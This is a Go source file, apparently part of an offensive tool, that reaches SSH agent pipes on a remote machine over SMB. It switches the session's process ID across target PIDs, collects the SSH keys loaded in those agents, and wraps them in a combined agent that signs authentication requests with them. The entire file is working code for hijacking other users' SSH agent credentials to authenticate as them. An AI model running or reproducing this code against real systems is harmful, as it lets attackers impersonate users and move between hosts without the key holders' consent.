package main

import (
	"context"
	"errors"
	"fmt"
	"io"
	"net"
	"strings"
	"sync"

	smb "github.com/TheManticoreProject/Manticore/network/smb/smb_v20/client"
	"golang.org/x/crypto/ssh"
	"golang.org/x/crypto/ssh/agent"
)

type pidSigner func(uint32, ssh.PublicKey, []byte, agent.SignatureFlags) (*ssh.Signature, error)

// A snapshot of the discovered keys. All SMB signing operations share one
// mutex because the session's ProcessID and transport are mutable.
type unionAgent struct {
	signingAgent
	mu     sync.Mutex
	keys   []*agent.Key
	routes map[string][]uint32
	signAt pidSigner
}

func newUnionAgent(findings []accessibleUser, signAt pidSigner) (*unionAgent, error) {
	u := &unionAgent{routes: map[string][]uint32{}, signAt: signAt}
	for _, finding := range keyCatalogue(findings) {
		key, _, _, _, err := ssh.ParseAuthorizedKey([]byte(finding.PublicKey))
		if err != nil {
			return nil, fmt.Errorf("parse discovered public key %s: %w", finding.Fingerprint, err)
		}
		blob := key.Marshal()
		u.keys = append(u.keys, &agent.Key{Format: key.Type(), Blob: blob, Comment: strings.Join(finding.Comments, "; ")})
		u.routes[string(blob)] = append([]uint32(nil), findingPIDs(finding)...)
	}
	return u, nil
}

func (u *unionAgent) List() ([]*agent.Key, error) {
	keys := make([]*agent.Key, 0, len(u.keys))
	for _, key := range u.keys {
		copyKey := *key
		copyKey.Blob = append([]byte(nil), key.Blob...)
		keys = append(keys, &copyKey)
	}
	return keys, nil
}

func (u *unionAgent) Sign(key ssh.PublicKey, data []byte) (*ssh.Signature, error) {
	return u.SignWithFlags(key, data, 0)
}

func (u *unionAgent) SignWithFlags(key ssh.PublicKey, data []byte, flags agent.SignatureFlags) (*ssh.Signature, error) {
	u.mu.Lock()
	defer u.mu.Unlock()
	pids := u.routes[string(key.Marshal())]
	if len(pids) == 0 {
		return nil, fmt.Errorf("the requested key is not in the combined agent")
	}
	var last error
	for _, pid := range pids {
		sig, err := u.signAt(pid, key, data, flags)
		if err == nil {
			return sig, nil
		}
		last = fmt.Errorf("PID %d: %w", pid, err)
		var networkError net.Error
		if errors.As(err, &networkError) || errors.Is(err, context.Canceled) {
			break
		}
	}
	return nil, fmt.Errorf("none of the discovered PIDs could sign with %s: %w", ssh.FingerprintSHA256(key), last)
}

func (u *unionAgent) Signers() ([]ssh.Signer, error) {
	var signers []ssh.Signer
	for _, key := range u.keys {
		public, err := ssh.ParsePublicKey(key.Blob)
		if err != nil {
			return nil, err
		}
		signers = append(signers, &unionSigner{agent: u, public: public})
	}
	return signers, nil
}

func (*unionAgent) Extension(string, []byte) ([]byte, error) {
	return nil, agent.ErrExtensionUnsupported
}

type unionSigner struct {
	agent  *unionAgent
	public ssh.PublicKey
}

func (s *unionSigner) PublicKey() ssh.PublicKey { return s.public }
func (s *unionSigner) Sign(_ io.Reader, data []byte) (*ssh.Signature, error) {
	return s.agent.Sign(s.public, data)
}
func (s *unionSigner) SignWithAlgorithm(random io.Reader, data []byte, algorithm string) (*ssh.Signature, error) {
	public := s.public
	if cert, ok := public.(*ssh.Certificate); ok {
		public = cert.Key
	}
	if algorithm == "" || algorithm == public.Type() {
		return s.Sign(random, data)
	}
	switch algorithm {
	case ssh.KeyAlgoRSASHA256:
		return s.agent.SignWithFlags(s.public, data, agent.SignatureFlagRsaSha256)
	case ssh.KeyAlgoRSASHA512:
		return s.agent.SignWithFlags(s.public, data, agent.SignatureFlagRsaSha512)
	default:
		return nil, fmt.Errorf("unsupported SSH signature algorithm %q", algorithm)
	}
}

var _ agent.ExtendedAgent = (*unionAgent)(nil)
var _ ssh.AlgorithmSigner = (*unionSigner)(nil)

func combinedAgent(ctx context.Context, req request, client *smb.Client) (agent.ExtendedAgent, []accessibleUser, error) {
	var findings []accessibleUser
	for _, pid := range req.PIDs {
		if err := ctx.Err(); err != nil {
			return nil, nil, err
		}
		keys, err := pidIdentities(client, pid)
		if err != nil {
			return nil, nil, fmt.Errorf("The agent identities for PID %d could not be read: %w", pid, err)
		}
		findings = append(findings, keys...)
	}
	findings = uniqueFindings(findings)
	if len(findings) == 0 {
		return nil, nil, fmt.Errorf("No SSH agent keys were found through the requested PIDs")
	}
	u, err := newUnionAgent(findings, func(pid uint32, key ssh.PublicKey, data []byte, flags agent.SignatureFlags) (*ssh.Signature, error) {
		if err := ctx.Err(); err != nil {
			return nil, err
		}
		client.ProcessID = pid
		handle, err := openAgent(client)
		if err != nil {
			return nil, err
		}
		defer client.CloseFile(handle)
		return agent.NewClient(&pipeStream{client: client, handle: handle}).SignWithFlags(key, data, flags)
	})
	return u, findings, err
}
